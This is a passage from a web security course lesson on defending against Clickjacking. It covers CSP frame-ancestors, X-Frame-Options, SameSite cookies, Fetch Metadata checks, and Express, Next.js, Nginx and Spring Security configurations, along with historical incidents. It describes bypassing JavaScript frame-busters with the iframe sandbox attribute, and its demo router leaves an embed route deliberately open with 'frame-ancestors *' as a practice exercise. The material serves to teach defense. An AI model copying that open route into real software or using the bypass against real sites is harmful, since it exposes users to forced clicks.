<div class="pitfall co-tieu-de"><p><strong>Trap — trusting CSRF tokens or JavaScript frame-busters to stop Clickjacking.</strong> A CSRF token only proves that the request carried a secret from your own UI; in Clickjacking, your own UI <em>is</em> what the victim clicked! Meanwhile, any JavaScript check like <code>if (top !== self) top.location = self.location</code> is trivially killed by <code>&lt;iframe sandbox="allow-forms"&gt;</code> (which blocks scripts altogether while still letting plain HTML forms submit) or <code>sandbox="allow-scripts allow-forms"</code> (which runs your page's JS but silently blocks <code>top.location</code>!). Never rely on client-side JS as your primary Clickjacking guard — enforce it with HTTP response headers.</p></div>

<h3>3. The real browser shields: X-Frame-Options vs. CSP frame-ancestors</h3>
<p>Because the attacker controls the outer webpage, the <em>only</em> trustworthy referee is the victim's browser itself — reading <strong>HTTP response headers</strong> sent by your server before painting a single pixel inside an <code>&lt;iframe&gt;</code>, <code>&lt;frame&gt;</code>, <code>&lt;embed&gt;</code>, or <code>&lt;object&gt;</code>. Two headers exist, and you must know exactly how they relate:</p>

<h4>A. <code>X-Frame-Options</code> (the legacy header from 2009)</h4>
<p>Originally introduced by Microsoft in Internet Explorer 8 and later documented in RFC 7034, <code>X-Frame-Options</code> gives you only two valid choices today:</p>
<ul>
  <li><code>X-Frame-Options: DENY</code> — forbid <strong>every</strong> page (including your own!) from embedding this response in a frame.</li>
  <li><code>X-Frame-Options: SAMEORIGIN</code> — allow framing only when the embedding ancestor(s) share the exact same <code>origin</code> (<code>scheme + host + port</code>) as the framed page.</li>
  <li><strong>Do NOT use <code>X-Frame-Options: ALLOW-FROM https://partner.example</code>!</strong> It is <strong>obsolete</strong> and completely ignored by modern Chrome, Firefox, Safari, and Edge. If you send only <code>ALLOW-FROM</code> without CSP <code>frame-ancestors</code>, modern browsers treat your page as having <em>no Clickjacking protection at all</em>!</li>
</ul>

<h4>B. <code>Content-Security-Policy: frame-ancestors</code> (the modern standard)</h4>
<p>In <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>, you met Content Security Policy (CSP) for stopping XSS and noticed <code>frame-ancestors</code> in the core directive table. Here is where <code>frame-ancestors</code> takes center stage. Compared to <code>X-Frame-Options</code>, <code>frame-ancestors</code> solves four major headaches at once:</p>
<ol>
  <li><strong>Granular partner allowlists:</strong> You can forbid everyone (<code>frame-ancestors 'none'</code>), allow only yourself (<code>frame-ancestors 'self'</code>), or allow specific trusted partner origins (<code>frame-ancestors 'self' https://portal.fpt.edu.vn</code>) — something <code>X-Frame-Options</code> cannot do.</li>
  <li><strong>Full ancestor-chain verification:</strong> Suppose <code>evil.example</code> embeds <code>portal.fpt.edu.vn</code>, which embeds <code>app.labflow.vn/embed/room-schedule</code>. Because <code>frame-ancestors</code> inspects <em>every single ancestor</em> up to the top-level browser tab, the browser spots <code>evil.example</code> at the top of the chain and <strong>blocks the entire frame</strong>.</li>
  <li><strong>Clear precedence:</strong> Whenever a modern browser sees CSP <code>frame-ancestors</code>, it <strong>obeys <code>frame-ancestors</code> and ignores <code>X-Frame-Options</code></strong>. That lets you safely ship <code>X-Frame-Options: DENY</code> as a fallback for ancient browsers while modern browsers enforce <code>frame-ancestors</code>.</li>
  <li><strong>Safe rollout with Report-Only:</strong> Just like in <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>, if you are inheriting a legacy company app and are unsure which partner portals legitimately embed your pages, you can ship <code>Content-Security-Policy-Report-Only: frame-ancestors 'self'; report-to csp-endpoint</code> first to collect real reports before switching to enforcement!</li>
</ol>

<p><strong>Put both headers side by side:</strong></p>
<table>
  <thead>
    <tr>
      <th>Feature</th>
      <th><code>X-Frame-Options</code></th>
      <th><code>CSP: frame-ancestors</code></th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Status</td>
      <td>Legacy fallback (still widely honored for <code>DENY</code> / <code>SAMEORIGIN</code>)</td>
      <td><strong>Modern primary standard</strong> (W3C CSP Level 2 / 3)</td>
    </tr>
    <tr>
      <td>Block all framing</td>
      <td><code>X-Frame-Options: DENY</code></td>
      <td><code>Content-Security-Policy: frame-ancestors 'none'</code></td>
    </tr>
    <tr>
      <td>Allow same origin only</td>
      <td><code>X-Frame-Options: SAMEORIGIN</code></td>
      <td><code>Content-Security-Policy: frame-ancestors 'self'</code></td>
    </tr>
    <tr>
      <td>Allow specific external partner(s)</td>
      <td><strong>Unsupported</strong> (<code>ALLOW-FROM</code> is obsolete &amp; ignored)</td>
      <td><code>frame-ancestors 'self' https://portal.fpt.edu.vn</code></td>
    </tr>
    <tr>
      <td>Works inside HTML <code>&lt;meta&gt;</code> tag?</td>
      <td><strong>No</strong> — ignored by browsers</td>
      <td><strong>No</strong> — ignored in <code>&lt;meta&gt;</code>; MUST be an HTTP header!</td>
    </tr>
    <tr>
      <td>Covered by <code>default-src 'none'</code>?</td>
      <td>Not applicable</td>
      <td><strong>No!</strong> <code>frame-ancestors</code> NEVER falls back to <code>default-src</code></td>
    </tr>
    <tr>
      <td>Precedence when both sent</td>
      <td>Ignored by modern browsers that support <code>frame-ancestors</code></td>
      <td><strong>Wins</strong> in all modern browsers</td>
    </tr>
  </tbody>
</table>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-3-clickjacking-a2.webp" alt="Comparison between fragile JavaScript frame-busting bypassed by an iframe sandbox attribute and nested frames versus defense in depth using CSP frame-ancestors across the full ancestor chain, X-Frame-Options fallback, and SameSite cookies."></p>
<p><em>Above:</em> Left — fragile JS frame-busting gets locked inside an <code>&lt;iframe sandbox&gt;</code> cage while nested frames sneak through. Right — modern defense in depth checks every ancestor ring with CSP <code>frame-ancestors</code>, backs it up with <code>X-Frame-Options</code> for legacy browsers, and keeps cookies locked with <code>SameSite</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — thinking <code>Content-Security-Policy: default-src 'self'</code> blocks Clickjacking (or putting <code>frame-ancestors</code> in a <code>&lt;meta&gt;</code> tag).</strong> By W3C CSP specification, <code>frame-ancestors</code> is one of the special directives that <em>never</em> inherits from <code>default-src</code>. A page with <code>Content-Security-Policy: default-src 'none'</code> and no <code>frame-ancestors</code> (and no <code>X-Frame-Options</code>) is still <strong>100% embeddable by any attacker site</strong>! Likewise, placing <code>frame-ancestors</code> or <code>X-Frame-Options</code> inside an HTML <code>&lt;meta http-equiv&gt;</code> tag is silently ignored by browsers. Always send them as real HTTP response headers.</p></div>

<p>Let us prove every one of these browser specification rules locally with <strong>Demo 2</strong> (<code>chay/sec-5-3-clickjacking/02-xfo-vs-frame-ancestors.mjs</code>). Watch how the evaluator handles 7 tricky real-world cases:</p>
<p><em>Quick syntax note:</em> in the full script file (and in Demo 3), <code>import { pathToFileURL } from 'node:url';</code> paired with <code>if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href)</code> is cross-platform Node.js ES Modules syntax — <code>pathToFileURL</code> converts Windows paths (<code>C:&#92;...</code>) and paths containing spaces or special characters into standard <code>file:///...</code> URLs. That guarantees the demo loop runs reliably on macOS, Linux, and Windows PowerShell when you execute the file directly (<code>node 02-...mjs</code>), while staying silent when Demo 3 or Demo 4 imports <code>evaluateFramingDecision</code> as a reusable function.</p>
<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-5-3-clickjacking/02-xfo-vs-frame-ancestors.mjs</span>
<span class="tok-comment">// Run: node chay/sec-5-3-clickjacking/02-xfo-vs-frame-ancestors.mjs</span>

import { pathToFileURL } from 'node:url';

function normalizeHeaders(headers = {}) {
  const out = {};
  for (const [k, v] of Object.entries(headers)) out[k.toLowerCase()] = String(v);
  return out;
}

function parseFrameAncestors(cspHeader) {
  if (!cspHeader) return null;
  const directives = cspHeader.split(';').map((d) =&gt; d.trim()).filter(Boolean);
  for (const dir of directives) {
    const tokens = dir.split(/&#92;s+/);
    if (tokens[0].toLowerCase() === 'frame-ancestors') return tokens.slice(1);
  }
  <span class="tok-comment">// IMPORTANT: per W3C CSP3 spec, frame-ancestors NEVER falls back to default-src!</span>
  return null;
}

function sourceMatchesOrigin(source, ancestorOrigin, targetOrigin) {
  const s = source.toLowerCase();
  if (s === "'none'") return false;
  if (s === "'self'") return ancestorOrigin === targetOrigin;
  if (s === '*') return ancestorOrigin.startsWith('http://') || ancestorOrigin.startsWith('https://');
  if (s === 'https:' || s === 'http:') return ancestorOrigin.startsWith(s + '//');
  if (!s.includes('*')) return ancestorOrigin.toLowerCase() === s;

  const targetUrl = new URL(ancestorOrigin);
  const match = s.match(/^(https?):&#92;/&#92;/&#92;*&#92;.(.+)$/);
  if (!match) return false;
  const [, scheme, suffix] = match;
  return (
    targetUrl.protocol === scheme + ':' &amp;&amp;
    targetUrl.hostname.endsWith('.' + suffix) &amp;&amp;
    targetUrl.hostname.length &gt; suffix.length + 1
  );
}

export function evaluateFramingDecision({
  targetOrigin, ancestorChain, httpHeaders = {}, metaTags = {}, supportsCspFrameAncestors = true,
}) {
  const headers = normalizeHeaders(httpHeaders);
  const metaIgnored = Boolean(metaTags.cspFrameAncestors || metaTags.xFrameOptions);

  <span class="tok-comment">// 1. Modern browsers: CSP frame-ancestors overrides X-Frame-Options</span>
  if (supportsCspFrameAncestors) {
    const faSources = parseFrameAncestors(headers['content-security-policy']);
    if (faSources !== null) {
      if (faSources.includes("'none'")) {
        return { allowed: false, enforcedBy: "CSP frame-ancestors 'none'", metaIgnored };
      }
      for (const ancestor of ancestorChain) {
        const ok = faSources.some((src) =&gt; sourceMatchesOrigin(src, ancestor, targetOrigin));
        if (!ok) {
          return {
            allowed: false,
            enforcedBy: 'CSP frame-ancestors (rejected ancestor ' + ancestor + ')',
            metaIgnored,
          };
        }
      }
      return { allowed: true, enforcedBy: 'CSP frame-ancestors (all ancestors matched)', metaIgnored };
    }
  }

  <span class="tok-comment">// 2. Fallback to X-Frame-Options when CSP frame-ancestors is absent or browser is legacy</span>
  const xfo = (headers['x-frame-options'] || '').trim().toUpperCase();
  if (xfo === 'DENY') return { allowed: false, enforcedBy: 'X-Frame-Options: DENY', metaIgnored };
  if (xfo === 'SAMEORIGIN') {
    const allSame = ancestorChain.every((a) =&gt; a === targetOrigin);
    return {
      allowed: allSame,
      enforcedBy: allSame
        ? 'X-Frame-Options: SAMEORIGIN (all ancestors same-origin)'
        : 'X-Frame-Options: SAMEORIGIN (cross-origin ancestor blocked)',
      metaIgnored,
    };
  }
  if (xfo.startsWith('ALLOW-FROM')) {
    return {
      allowed: true,
      enforcedBy: 'IGNORED (X-Frame-Options ALLOW-FROM is obsolete in modern browsers)',
      metaIgnored,
    };
  }

  return { allowed: true, enforcedBy: 'NO_FRAMING_POLICY (framing allowed by default)', metaIgnored };
}

<span class="tok-comment">// Entrypoint guard: runs the 7 cases only when executed directly (works on macOS, Linux, and Windows)</span>
if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  <span class="tok-comment">// ... runs the 7 cases shown in the real output below (full loop in chay/sec-5-3-clickjacking/02-xfo-vs-frame-ancestors.mjs)</span>
}</code></pre>
<p>Real output from running <code>node chay/sec-5-3-clickjacking/02-xfo-vs-frame-ancestors.mjs</code>:</p>
<div class="out">Target origin: https://app.labflow.vn

1. Only default-src self (NO frame-ancestors, NO XFO)
  Ancestors: https://evil.example
  Verdict  : ALLOW | Reason: NO_FRAMING_POLICY (framing allowed by default)
2. Obsolete X-Frame-Options: ALLOW-FROM on modern browser
  Ancestors: https://evil.example
  Verdict  : ALLOW | Reason: IGNORED (X-Frame-Options ALLOW-FROM is obsolete in modern browsers)
3. Putting frame-ancestors inside HTML &lt;meta&gt; tag only
  Ancestors: https://evil.example
  Verdict  : ALLOW | Reason: NO_FRAMING_POLICY (framing allowed by default) | &lt;meta&gt; ignored!
4. Nested iframe chain: evil -&gt; app.labflow.vn -&gt; target (frame-ancestors self)
  Ancestors: https://evil.example -&gt; https://app.labflow.vn
  Verdict  : BLOCK | Reason: CSP frame-ancestors (rejected ancestor https://evil.example)
5. Partner allowlist with frame-ancestors overrides X-Frame-Options: DENY
  Ancestors: https://portal.fpt.edu.vn
  Verdict  : ALLOW | Reason: CSP frame-ancestors (all ancestors matched)
6. Legacy browser (no CSP) falls back to X-Frame-Options: DENY
  Ancestors: https://evil.example
  Verdict  : BLOCK | Reason: X-Frame-Options: DENY
7. Production default: frame-ancestors none + X-Frame-Options DENY
  Ancestors: https://evil.example
  Verdict  : BLOCK | Reason: CSP frame-ancestors 'none'</div>

<p>Pause and look closely at that real output: <strong>Cases 1, 2, and 3</strong> (setting only <code>default-src 'self'</code>, using obsolete <code>ALLOW-FROM</code>, and placing the directive inside a <code>&lt;meta&gt;</code> tag) all result in <code>ALLOW</code> even though they look protected! By contrast, <strong>Case 4</strong> is a proper block proving why <code>frame-ancestors</code> inspects the entire ancestor chain: even when the immediate parent is <code>https://app.labflow.vn</code> itself, having <code>https://evil.example</code> at the top of the nested chain triggers an immediate <code>BLOCK</code>.</p>

<h3>4. Defense in depth: SameSite cookies, Sec-Fetch-Dest, and route-aware framing policy</h3>
<p>In real applications, framing protection is not just one header — it is a four-layer stack where each layer covers a different failure mode:</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Layer 1 · CSP frame-ancestors</span><span class="lz-v">Primary browser guard on every HTML/document response: default to <code>frame-ancestors 'none'</code>, or narrow strictly to <code>'self'</code> / exact partner origins on dedicated read-only embed routes.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 2 · X-Frame-Options</span><span class="lz-v">Legacy browser fallback: pair <code>X-Frame-Options: DENY</code> with <code>frame-ancestors 'none'</code> (or <code>SAMEORIGIN</code> with <code>frame-ancestors 'self'</code>). Omit <code>DENY</code> only on explicit cross-origin partner embed routes.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 3 · SameSite cookies</span><span class="lz-v">Cookies marked <code>SameSite=Lax</code> or <code>SameSite=Strict</code> (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Lesson 4.2</a> &amp; <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>) are withheld by browsers inside cross-site <code>&lt;iframe&gt;</code>s — turning a framed sensitive page into a logged-out screen. Remember its blind spots: it does <em>not</em> help if cookies use <code>SameSite=None</code>, if a sibling subdomain (<code>promo.labflow.vn</code>) frames your app (<em>same-site</em>!), or on unauthenticated/OAuth consent flows.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 4 · Sec-Fetch-Dest + UI confirmation</span><span class="lz-v">Inspect Fetch Metadata on the server: when <code>Sec-Fetch-Dest</code> is <code>iframe</code>/<code>frame</code>/<code>object</code>/<code>embed</code> on a non-embed route, reject with <code>403</code> before rendering sensitive HTML. For destructive actions (account deletion, password/email change, wire transfer), require re-authentication or typing a confirmation word so a single blind click can never destroy an account.</span></div>
</div>

<p>Let us build and run <strong>Demo 3</strong> (<code>chay/sec-5-3-clickjacking/03-phong-thu-da-lop-clickjacking.mjs</code>): a hardened LabFlow router that separates sensitive default routes (<code>/account/settings</code>) from a strictly read-only partner widget route (<code>/embed/room-schedule</code>) — and deliberately leaves a <code>// TODO</code> bug on <code>/embed/internal-preview</code> for you to fix in the Practice section!</p>
<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-5-3-clickjacking/03-phong-thu-da-lop-clickjacking.mjs</span>
<span class="tok-comment">// Run: node chay/sec-5-3-clickjacking/03-phong-thu-da-lop-clickjacking.mjs</span>

import { pathToFileURL } from 'node:url';
import { evaluateFramingDecision } from './02-xfo-vs-frame-ancestors.mjs';

const FRAMED_DESTINATIONS = new Set(['iframe', 'frame', 'object', 'embed']);

export function createFramingHardenedLabFlowApp({
  origin = 'https://app.labflow.vn',
  allowedEmbedPartners = ['https://portal.fpt.edu.vn'],
} = {}) {
  const partnerList = allowedEmbedPartners.join(' ');

  function handleRequest({ method = 'GET', path = '/', headers = {} }) {
    const norm = {};
    for (const [k, v] of Object.entries(headers)) norm[k.toLowerCase()] = String(v);

    const fetchDest = (norm['sec-fetch-dest'] || '').toLowerCase();
    const fetchSite = (norm['sec-fetch-site'] || '').toLowerCase();
    const isFramedRequest = FRAMED_DESTINATIONS.has(fetchDest);

    <span class="tok-comment">// Route 1: Public read-only schedule widget approved for specific partner portals</span>
    if (method === 'GET' &amp;&amp; path === '/embed/room-schedule') {
      return {
        status: 200,
        headers: {
          'Content-Type': 'text/html; charset=utf-8',
          'Content-Security-Policy':
            "default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self' " + partnerList,
          'X-Content-Type-Options': 'nosniff',
        },
        body: { widget: 'room-schedule', readOnly: true, roomsFree: ['B301', 'B305'] },
      };
    }

    <span class="tok-comment">// Route 2: Internal same-origin preview route (used ONLY inside LabFlow dashboard)</span>
    <span class="tok-comment">// TODO (Practice): tighten frame-ancestors * -&gt; 'self', add X-Frame-Options: SAMEORIGIN,</span>
    <span class="tok-comment">// and block cross-site Sec-Fetch-Dest: iframe!</span>
    if (method === 'GET' &amp;&amp; path === '/embed/internal-preview') {
      return {
        status: 200,
        headers: {
          'Content-Type': 'text/html; charset=utf-8',
          'Content-Security-Policy': "default-src 'self'; frame-ancestors *",
        },
        body: { preview: 'lab-floorplan', internalOnly: true },
      };
    }

    <span class="tok-comment">// Default policy for ALL sensitive pages and API routes</span>
    const defaultHeaders = {
      'Content-Type': 'text/html; charset=utf-8',
      'Content-Security-Policy':
        "default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'",
      'X-Frame-Options': 'DENY',
      'Set-Cookie': '__Host-sid=demo-session; HttpOnly; Secure; Path=/; SameSite=Lax',
      'X-Content-Type-Options': 'nosniff',
    };

    <span class="tok-comment">// Layer 4: Server-side Fetch Metadata check rejects framed loads early</span>
    if (isFramedRequest &amp;&amp; fetchSite &amp;&amp; fetchSite !== 'none') {
      return {
        status: 403,
        headers: defaultHeaders,
        body: { error: 'FRAMING_NOT_ALLOWED', secFetchDest: fetchDest, secFetchSite: fetchSite },
      };
    }

    if (method === 'GET' &amp;&amp; path === '/account/settings') {
      return {
        status: 200,
        headers: defaultHeaders,
        body: { page: 'account-settings', sensitiveActions: ['change-email', 'delete-booking'] },
      };
    }

    return { status: 404, headers: defaultHeaders, body: { error: 'NOT_FOUND' } };
  }

  return { origin, handleRequest };
}

<span class="tok-comment">// Entrypoint guard: runs the 4 scenarios only when executed directly (macOS, Linux, and Windows)</span>
if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  <span class="tok-comment">// ... runs checks A–D shown below (full script in chay/sec-5-3-clickjacking/03-phong-thu-da-lop-clickjacking.mjs)</span>
}</code></pre>
<p>Real output from running <code>node chay/sec-5-3-clickjacking/03-phong-thu-da-lop-clickjacking.mjs</code>:</p>
<div class="out">A. Evil site frames /account/settings (with Sec-Fetch-Dest: iframe)
  HTTP status     : 403
  CSP header      : default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
  XFO header      : DENY
  Browser verdict : BLOCK (CSP frame-ancestors 'none')

B. Approved partner frames /embed/room-schedule
  HTTP status     : 200
  CSP header      : default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self' https://portal.fpt.edu.vn
  XFO header      : (none)
  Browser verdict : ALLOW (CSP frame-ancestors (all ancestors matched))

C. Unapproved site frames /embed/room-schedule
  HTTP status     : 200
  CSP header      : default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self' https://portal.fpt.edu.vn
  XFO header      : (none)
  Browser verdict : BLOCK (CSP frame-ancestors (rejected ancestor https://fake-fpt.example))

D. Nested attack: evil -&gt; portal.fpt.edu.vn -&gt; /embed/room-schedule
  HTTP status     : 200
  CSP header      : default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self' https://portal.fpt.edu.vn
  XFO header      : (none)
  Browser verdict : BLOCK (CSP frame-ancestors (rejected ancestor https://free-voucher.example))</div>

<p><strong>Want to click the invisible iframe trap yourself in Chrome or Edge?</strong> We also included a ready-to-run two-server local lab at <code>chay/sec-5-3-clickjacking/05-lab-trinh-duyet-cuc-bo.mjs</code> (illustrative browser demo — not run with <code>.out</code> here because the visual experience happens inside your browser window!). Run it on your Mac or Windows machine, open <code>http://127.0.0.1:18554</code>, drag the opacity slider to watch LabFlow's red button appear right over the green voucher button, click once to see your terminal log <code>DELETED by click!</code>, then restart with <code>HARDENED=1</code> and watch Chrome block the iframe in DevTools Console:</p>
<pre><code class="language-bash"><span class="tok-comment"># Step 1: Start vulnerable LabFlow (18553) + decoy voucher site (18554) on 127.0.0.1</span>
node chay/sec-5-3-clickjacking/05-lab-trinh-duyet-cuc-bo.mjs
<span class="tok-comment"># Open http://127.0.0.1:18554 in Chrome/Edge, slide opacity, click once, then press Ctrl+C</span>

<span class="tok-comment"># Step 2: Turn on CSP frame-ancestors 'none' + X-Frame-Options: DENY and reload 18554</span>
HARDENED=1 node chay/sec-5-3-clickjacking/05-lab-trinh-duyet-cuc-bo.mjs
<span class="tok-comment"># Windows PowerShell: $env:HARDENED="1"; node chay/sec-5-3-clickjacking/05-lab-trinh-duyet-cuc-bo.mjs</span></code></pre>

<h3>5. Production configuration: Express, Next.js, Nginx — and Over in Spring Boot (Java)</h3>
<p>Because your real VPS stack runs <strong>Next.js + Express + Nginx</strong> (and you are also studying <strong>Spring Boot</strong>), let us see the exact framing configuration in all four places. Every snippet below is illustrative production config (not executed directly in this lesson; it enforces the exact same headers verified in Demo 3 above).</p>

<h4>Node.js / Express + Helmet, Next.js, and Nginx</h4>
<pre><code class="language-javascript"><span class="tok-comment">// 1) Express + helmet (recommended Node.js middleware — illustrative)</span>
import express from 'express';
import helmet from 'helmet';

const app = express();

<span class="tok-comment">// Global default: block ALL framing everywhere</span>
app.use(helmet({
  frameguard: { action: 'deny' }, <span class="tok-comment">// X-Frame-Options: DENY</span>
  contentSecurityPolicy: {
    directives: {
      defaultSrc: ["'self'"],
      objectSrc: ["'none'"],
      baseUri: ["'none'"],
      frameAncestors: ["'none'"],
    },
  },
}));

<span class="tok-comment">// Explicit exception ONLY for a read-only partner widget route</span>
app.get('/embed/room-schedule', (req, res) =&gt; {
  res.removeHeader('X-Frame-Options');
  res.setHeader(
    'Content-Security-Policy',
    "default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self' https://portal.fpt.edu.vn"
  );
  res.send('&lt;h1&gt;Room Schedule (Read-only)&lt;/h1&gt;');
});</code></pre>

<pre><code class="language-javascript"><span class="tok-comment">// 2) Next.js (next.config.mjs — illustrative)</span>
<span class="tok-comment">// Note: Unlike Express (res.removeHeader), Next.js headers() has no removeHeader helper and merges</span>
<span class="tok-comment">// matching rules. Exclude /embed/room-schedule from the default rule so X-Frame-Options: DENY is NOT sent there.</span>
const nextConfig = {
  async headers() {
    return [
      {
        source: '/((?!embed/room-schedule).*)',
        headers: [
          { key: 'X-Frame-Options', value: 'DENY' },
          {
            key: 'Content-Security-Policy',
            value: "default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'",
          },
        ],
      },
      {
        <span class="tok-comment">// Dedicated rule for the read-only partner embed page (omits X-Frame-Options: DENY)</span>
        source: '/embed/room-schedule',
        headers: [
          {
            key: 'Content-Security-Policy',
            value: "default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self' https://portal.fpt.edu.vn",
          },
        ],
      },
    ];
  },
};
export default nextConfig;</code></pre>

<pre><code class="language-text"><span class="tok-comment"># 3) Nginx reverse proxy (illustrative — note "http2 on;" for Nginx &gt;= 1.25.1 and "always"!)</span>
server {
    listen 443 ssl;
    http2 on; # Nginx &gt;= 1.25.1 (replaces the deprecated "listen 443 ssl http2;" syntax)
    server_name app.labflow.vn;

    # "always" guarantees framing headers are STILL sent on 401/403/404/500 responses
    add_header X-Frame-Options "DENY" always;
    add_header Content-Security-Policy "default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'" always;

    location / {
        proxy_pass http://127.0.0.1:3000;
    }
}</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Trap — Nginx <code>add_header</code> inheritance and duplicate headers across Nginx + Express/Next.js.</strong> Two real VPS production bugs happen constantly here: (1) In Nginx, if a nested <code>location /api/ { add_header Cache-Control "no-store"; }</code> defines <em>any</em> <code>add_header</code> directive of its own, Nginx silently <strong>drops all <code>add_header</code> directives inherited from the parent <code>server</code> block</strong> — suddenly leaving that route with zero <code>X-Frame-Options</code> and zero CSP! (2) If both Nginx and Express send separate <code>Content-Security-Policy</code> headers, browsers enforce the <em>intersection</em> (most restrictive of both), which can accidentally break a legitimate partner embed route when Nginx still forces <code>frame-ancestors 'none'</code>. Pick <strong>one clear owner</strong> per route (usually the app when routes differ, or Nginx using a shared <code>include security-headers.conf;</code> snippet) and always check with <code>curl -I</code>.</p></div>

<h4>Over in Spring Boot (Java — Spring Security 6)</h4>
<p>Good news if you are building backends with Spring Boot 3 / Spring Security 6: <strong>Spring Security automatically sends <code>X-Frame-Options: DENY</code> on every response out of the box!</strong> However, it does <em>not</em> automatically set CSP <code>frame-ancestors</code> for you, and many students accidentally break protection when enabling the H2 database console in dev by copy-pasting <code>.frameOptions(frame -&gt; frame.disable())</code> into production. Here is the clean Spring Security 6 way (illustrative Java code — not executed in this lesson):</p>
<p><em>Quick Java syntax note:</em> <code>@Configuration</code> marks a class that defines Spring beans; <code>@Bean</code> registers the returned <code>SecurityFilterChain</code> with Spring; <code>@Order(1)</code> tells Spring to check the <code>/embed/**</code> chain <em>before</em> the default catch-all chain; and <code>headers -&gt; headers.frameOptions(...)</code> is a Java lambda configuring Spring Security's DSL fluently.</p>
<pre><code class="language-java"><span class="tok-comment">// Spring Boot 3 / Spring Security 6 — separate embed chain + hardened default chain (illustrative)</span>
import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.core.annotation.Order;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.web.SecurityFilterChain;

@Configuration
public class FramingSecurityConfig {

    @Bean
    @Order(1)
    public SecurityFilterChain partnerEmbedChain(HttpSecurity http) throws Exception {
        http
            .securityMatcher("/embed/room-schedule")
            .authorizeHttpRequests(auth -&gt; auth.anyRequest().permitAll())
            .headers(headers -&gt; headers
                .frameOptions(frame -&gt; frame.disable()) <span class="tok-comment">// Avoid XFO conflict on partner-only read-only widget</span>
                .contentSecurityPolicy(csp -&gt; csp
                    .policyDirectives("default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self' https://portal.fpt.edu.vn")
                )
            );
        return http.build();
    }

    @Bean
    @Order(2)
    public SecurityFilterChain defaultChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -&gt; auth.anyRequest().authenticated())
            .headers(headers -&gt; headers
                .frameOptions(frame -&gt; frame.deny()) <span class="tok-comment">// X-Frame-Options: DENY (also default)</span>
                .contentSecurityPolicy(csp -&gt; csp
                    .policyDirectives("default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'")
                )
            );
        return http.build();
    }
}</code></pre>
<p>Notice one subtle rule: if you only need internal same-origin frames (like a dev-only H2 console or an internal PDF preview), use <code>frame.sameOrigin()</code> paired with <code>frame-ancestors 'self'</code> — and put H2 console behind a <code>@Profile("dev")</code> guard so it never ships to production!</p>

<h3>6. Attacker's lens: historical Clickjacking incidents, advanced variants, detection, and Chapter 5 map</h3>
<p>Clickjacking is not just a classroom curiosity — it has produced famous real-world security incidents that directly shaped modern browsers:</p>
<ul>
  <li><strong>2008 — Coining "Clickjacking" &amp; Adobe Flash Player (CVE-2008-4503):</strong> Security researchers <strong>Robert Hansen</strong> and <strong>Jeremiah Grossman</strong> coined the term "clickjacking" in 2008 and demonstrated how an invisible frame over Adobe Flash Player's Settings Manager could trick a user into silently granting a malicious website access to their <strong>webcam and microphone</strong>. Adobe shipped urgent updates in October 2008, and browser vendors rushed to introduce <code>X-Frame-Options</code> (first shipped by Microsoft in Internet Explorer 8).</li>
  <li><strong>February 2009 — Twitter "Don't Click" worm (tweetbomb):</strong> A viral prank site displayed a tempting button saying <em>"Don't Click"</em> right underneath an invisible iframe loading Twitter's status-update page pre-filled with the same bait link via URL parameters. Every logged-in user who clicked out of curiosity unknowingly posted the exact same tweet to all their followers, spreading the worm across Twitter. Twitter initially blocked it with a JavaScript frame-busting snippet (later bypassed using the iframe <code>sandbox</code> attribute) — a textbook lesson on why framing protection must live in HTTP response headers rather than client-side JS.</li>
  <li><strong>2010 — Facebook "Likejacking" waves:</strong> Spammers hid transparent Facebook "Like" widgets beneath fake video play buttons and shocking news headlines. One click to "play the video" silently liked and reshared the spam link across the victim's friend feed.</li>
</ul>

<div class="note-ct"><strong>Lesson from a real student production project (14/11/2026):</strong> While authoring the Object Storage course and testing in a local MinIO lab (no production exploitation observed), a real student backend was found signing presigned R2 upload URLs with whatever <code>Content-Type</code> the client claimed — allowing active HTML/SVG files to be uploaded to a shared media domain. Why does that matter in a Clickjacking lesson too? Keep the two boundaries distinct: an active HTML/SVG file hosted on the <strong>exact same host (same-origin)</strong> slips right past <code>X-Frame-Options: SAMEORIGIN</code> (and <code>frame-ancestors 'self'</code>), while an HTML/SVG file hosted on a <strong>sibling subdomain (same-site)</strong> slips past <code>SameSite=Lax</code> cookies (even though <code>SAMEORIGIN</code> still blocks it cross-origin). Putting <code>CSP: frame-ancestors 'none'</code> (paired with <code>X-Frame-Options: DENY</code>) on sensitive pages stops <strong>both</strong> — because <code>'none'</code> forbids every framing ancestor, even your own origin and sibling subdomains. Forcing unknown uploads down to <code>application/octet-stream</code> (and serving user uploads from an isolated sandbox domain) eliminates both XSS and same-origin/same-site framing springboards.</div>

<h4>Advanced Clickjacking variants interviewers love to ask about</h4>
<ol>
